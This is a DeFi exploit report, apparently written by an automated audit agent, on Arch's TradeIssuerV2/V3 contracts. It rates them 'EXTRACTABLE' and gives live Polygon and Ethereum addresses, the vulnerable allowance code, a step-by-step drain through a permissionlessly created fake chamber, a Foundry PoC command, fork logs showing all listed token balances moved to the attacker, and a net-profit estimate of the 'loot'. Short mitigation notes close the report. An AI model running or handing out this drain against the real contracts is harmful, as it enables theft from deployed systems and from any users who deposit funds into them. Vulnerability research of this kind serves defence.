# Arch — TradeIssuerV2/V3 trusts caller-supplied `_allowanceTarget` and grants max allowance on any token held by the contract

## Identifier
- Campaign: remaining-defi-categories, wave 10, agent 12, target `arch` (queue rank 474)
- Verdict: **EXTRACTABLE** (no EX number assigned here; parent assigns)
- Chains: Polygon (`chainId 137`, exploitable now) and Ethereum (`chainId 1`, same bug, dust balance); pins Polygon `99440696`, Ethereum `26679616`
- Discovery: mandatory full discovery + deployer lineage (TradeIssuerV3 is a lineage periphery contract created by Arch deployer `0x35620cf0...`/`0x38133faf...`, NOT in DefiLlama adapter's 4 ETH owners + 1 Poly owner).

## Addresses
| Role | Address | Notes |
|---|---|---|
| Vulnerable periphery (Polygon) | `0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A` | `TradeIssuerV3`, owner `0xe560EfD37a77486aa0ecAed4203365BDe5363dbB`; holds 50 POL native (owner-only) + **3.376555070271659798 WEB3**, 0.000310096743616457 CHAIN, 0.010143027241432335 fxAEDY, 0.000027454984889392 fxADDY, 0.001224 USDC, 0.001 USDC.e, 3,041,586,392,208 wei WETH, 34 wei WBTC at pin |
| Vulnerable periphery (Ethereum) | `0xbbCA2AcBd87ce7A5e01fb56914D41F6a7E5c5a56` | `TradeIssuerV2`, owner `0xa3268730d162FA422Cd575dfBC35349409e6Badb`; holds 13,729 yvUSDT (0.013729 yvUSDT; PPS 1,156,412 -> ~0.01588 USDT) at pin; same `_executeInstructions` bug and **no** chamberGod validation |
| Vulnerable periphery (Polygon V2) | `0x2b13d2b9407d5776b0bb63c8cd144978b6b7ce58` | `TradeIssuerV2`; only scam/airdrop token dust (2,999.9e18 baseusd.org, 1 raw) |
| ChamberGod (both chains) | `0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF` | `createChamber(...)` is permissionless; owner ETH `0xa3268730...`, Poly `0xe560EfD3...` |
| Legitimate IssuerWizard | `0x60F56236CD3C1Ac146BD94F2006a1335BaA4c449` | registered wizard; used as wizard on attacker-created chamber |
| Allowed target used | `0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45` | Uniswap SwapRouter02 in `getAllowedTargets()`; `factory()` returns non-empty 32 bytes and is harmless |

## Bug
`TradeIssuerV3._executeInstructions` (and `TradeIssuerV2._executeInstructions`) takes each `ContractCallInstruction` from the caller and grants a **max allowance from the TradeIssuer contract to caller-chosen `_allowanceTarget` for caller-chosen `_sellToken`**:

```solidity
function _executeInstructions(ContractCallInstruction[] memory _contractCallInstructions) internal {
    for (uint256 i = 0; i < _contractCallInstructions.length; i++) {
        ContractCallInstruction memory currentInstruction = _contractCallInstructions[i];
        uint256 buyTokenBalanceBefore = currentInstruction._buyToken.balanceOf(address(this));
        _checkAndIncreaseAllowance(                                       // <-- both args caller-controlled
            address(currentInstruction._sellToken),
            currentInstruction._allowanceTarget,
            currentInstruction._sellAmount
        );
        _fillQuote(currentInstruction._target, currentInstruction._callData); // _target must be allowed & return non-empty
        uint256 buyTokenAmountBought = currentInstruction._buyToken.balanceOf(address(this)) - buyTokenBalanceBefore;
        if (currentInstruction._minBuyAmount > buyTokenAmountBought) revert UnderboughtAsset(...);
    }
}

function _checkAndIncreaseAllowance(address _tokenAddress, address _target, uint256 _requiredAmount) internal {
    if (_requiredAmount == 0) revert ZeroRequiredAmount();
    uint256 currentAllowance = IERC20(_tokenAddress).allowance(address(this), _target);
    if (currentAllowance < _requiredAmount) {
        IERC20(_tokenAddress).safeIncreaseAllowance(_target, type(uint256).max - currentAllowance);
    }
}
```

There is no relation check between `_allowanceTarget` and `_target` (the allowed router); `_allowanceTarget` is arbitrary. `_buyToken` is also caller-chosen (set it to `_sellToken` with `_minBuyAmount=0`; the `factory()` call does not change that balance, so the underbuy check passes).

**V3 validation is bypassable permissionlessly**: `mintFromToken` only checks `chamberGod.isWizard(_issuerWizard)` and `chamberGod.isChamber(_chamber)`. `ChamberGod.createChamber` is external/permissionless and accepts the legitimate `IssuerWizard` in its `_wizards` array (only `isWizard` is checked) with any non-zero constituent and quantity. An attacker deploys a fake ERC20, creates a chamber `[fakeToken]` with wizard `IssuerWizard` and themselves as manager, approves TradeIssuerV3 for 2 fake tokens, and calls `mintFromToken` with `mintAmount=1e18`. The instruction list grants max allowances on every real token held by TradeIssuerV3 to the attacker; the fake chamber mint consumes 1 fake token as the base token and succeeds; then attacker calls `transferFrom(TradeIssuerV3, attacker, balance)` on each token. V2 has no wizard/chamber check at all (only `IssuerWizard.issue` requires the chamber be in ChamberGod, satisfied by the same attacker-created chamber).

## Dead-code / verification note
The vulnerable source is verified on Etherscan V2 for both `TradeIssuerV2` (identical bytecode on ETH/Poly) and `TradeIssuerV3` (Polygon). Old `TradeIssuer` `0x548dda8f`/`0x70ad9206` use the older flow with fixed order/dex target and hold only dust (0.003043 USDC.e / 0.01 POL). `TradeIssuerV3 old` `0xc5f254ff...` is empty.

## Path / reproduction
PoC: `research/campaigns/remaining-defi-categories/waves/wave_10/work/arch/fuzz/test/ArchTradeIssuerExploit.t.sol`
```
cd [local-workspace]/research/campaigns/remaining-defi-categories/waves/wave_10/work/arch/fuzz
set -a; . [local-workspace]/.env; set +a
POLY_RPC="https://lb.drpc.org/ogrpc?network=polygon&dkey=$DRPC_API_KEY" \
  FOUNDRY_FUZZ_RUNS=1000 forge test --match-contract ArchTradeIssuerExploitTest -vv
```
Observed (`work/arch/fuzz/run_arch.log`):
```
[PASS] testFuzz_allowance_upgrade_model(uint256,uint256) (runs: 1000)
[PASS] testFuzz_pull_amount_model(uint256,uint256) (runs: 1000)
[PASS] test_control_invalid_wizard_reverts() (gas: 3665692)
[PASS] test_exploit_tradeIssuerV3_arbitrary_allowanceTarget() (gas: 5118818)
Logs:
  pinned_block: 99440696
  ti_pol_before: 50000000000000000000
  ti_web3_before: 3376555070271659798
  fake_token_used: 1000000000000000000
  attacker_web3_after: 3376555070271659798
  attacker_chain_after: 310096743616457
  attacker_fxaddy_after: 27454984889392
  attacker_fxaedy_after: 10143027241432335
  attacker_usdc_after: 1224
  attacker_usdce_after: 1000
  attacker_weth_after: 3041586392208
  attacker_wbtc_after: 34
  ti_web3_after: 0
  ti_chain_after: 0
  ti_pol_after: 50000000000000000000
```
Test flow: fork at Polygon `99440696` -> deploy fake ERC20 -> `ChamberGod.createChamber("Fake Chamber","FAKE",[fake],[1e18],[IssuerWizard],[attacker])` -> approve TradeIssuerV3 2e18 fake -> build 8 instructions (one per token: `_target=SwapRouter02`, `_allowanceTarget=attacker`, `_sellAmount=1`, `_buyToken=token`, `_minBuyAmount=0`, `_callData=factory()`) -> `mintFromToken(...,chamber,IssuerWizard,fake,2e18,1e18)` -> `transferFrom(TradeIssuerV3,attacker,balance)` for each token. Result: all listed balances moved to attacker; 50 POL native remains in TradeIssuerV3 because `transferEthToOwner` is `onlyOwner` and no other function pays pre-existing native.

## State reconciliation at Polygon pin 99440696
- TradeIssuerV3: native 50,000,000,000,000,000,000 wei = 50 POL; tokens before: WEB3 3,376,555,070,271,659,798; CHAIN 310,096,743,616,457; fxADDY 27,454,984,889,392; fxAEDY 10,143,027,241,432,335; USDC 1,224; USDC.e 1,000; WETH 3,041,586,392,208; WBTC 34. After: all 0; attacker received exact same balances; native unchanged 50 POL.
- Ethereum pin 26679616: TradeIssuerV2 `0xbbCA...` native 0, yvUSDT 13,729 units (6 decimals, PPS 1,156,412 -> 0.01588 USDT), WETH/USDC/ADDY 0. TradeIssuerV2 `0x2b13...` Poly only scam tokens.
- Other TradeIssuerV3 token balance includes airdrop spam tokens (`baseusd.org`, `blast2l.com`, `zerolends.com`, `web3stein.io`, BLAST) with no value, ignored.

## Economics
- Mark-to-spot (GeckoTerminal at pin): WEB3 = $0.568860 (thin Uniswap v3 WEB3/WETH pools: 0.3% pool `0x2ffdf61...` reserve $11.33, 1% pool `0x6d543fb...` reserve $23.77, 24h volume 0). 3.376555 WEB3 mark ~$1.92; constant-product sale into the 0.3% pool (~9.96 WEB3 / ~0.003495 WETH reserves) returns ~0.00088 WETH (~$1.43); combined across both pools ~$1.5-1.9. Other tokens: fxAEDY 0.01014 (unlisted; if near $1/unit ~$0.01), USDC 0.001224, USDC.e 0.001, WETH 0.000003 (~$0.0045), CHAIN/fxADDY dust, WBTC 34 wei negligible. Conservative realizable value ~$1.4-1.9.
- Gas: test gas 5,118,818 includes fake-token deploy + createChamber + exploit; Polygon gasPrice 275 gwei -> 0.001407675 POL ≈ $0.00008 at POL $0.0566. Net after gas **> $1.4** (or ~$1.9 at spot mark), clearly positive.
- Secondary Ethereum V2: 0.01588 USDT + dust; same bug, but dust-only, so not material standalone. Both contracts grant persistent max allowances, so any future token deposited into TradeIssuerV2/V3 (e.g., user `_baseToken` pulled by `mintFromToken` in a user tx, or tokens transferred for redemption) can also be pulled by the attacker at any time unless the owner sweeps/revokes or removes all allowed targets (TradeIssuer has no revoke-allowance function for arbitrary spenders; owner can `transferERC20ToOwner` before theft or remove allowed targets to stop the instruction path; a future deposit while any allowed target remains is stealable).
- 50 POL native held by TradeIssuerV3 is not extracted through this path (owner-only `transferEthToOwner`).

## Risks / notes
- The bug is a deterministic 1-tx drain conditional only on the attacker having a small amount of POL for gas and deploying a fake ERC20 + creating a chamber; no privileges, signatures, or victim cooperation required.
- Loot is bounded by current TradeIssuerV3 ERC20 balances and is small/tiny; WEB3 is thinly traded so realized USD may be lower than spot mark or sale may move price significantly; treat value as LOW-to-MEDIUM absolute. The persistent allowance makes any future token inflow stealable, which can raise impact if users resume using these periphery contracts.
- Owner/admin roles: ChamberGod owner, wizard ownerless/owned? IssuerWizard has no owner; TradeIssuerV2/V3 owner can remove allowed targets, transferERC20ToOwner, or transferEthToOwner; cannot retroactively revoke a granted allowance from the token contract (ERC20 allowance remains max until spent or owner induces token-specific blacklist; most tokens standard). Emergency mitigation: owner calls `transferERC20ToOwner` on all tokens and removes allowed targets; users should not approve/send funds through TradeIssuer until fixed.
- Other Arch components checked: Chamber/IssuerWizard/StreamingFeeWizard/RebalanceWizard permission/accounting, Gasworks/Permit2 paths, ArchNexus target whitelist, ArchRamp onlyArch, Archemist roles, old chambers/Archemists/Gasworks dust; ETH unverified bridges `0xe2c7` (0.258 WETH + 49.6 USDC + 18.14 ADDY), `0xd328` (0.1 ETH), `0x2e22` (0.358 USDC) are role-gated (all state-changing selectors simulated from random attacker revert); strategy `0x4e39` totalAssets 4 wei WBTC with Fraxlend shares/zero aave debt has no unprivileged withdraw path.
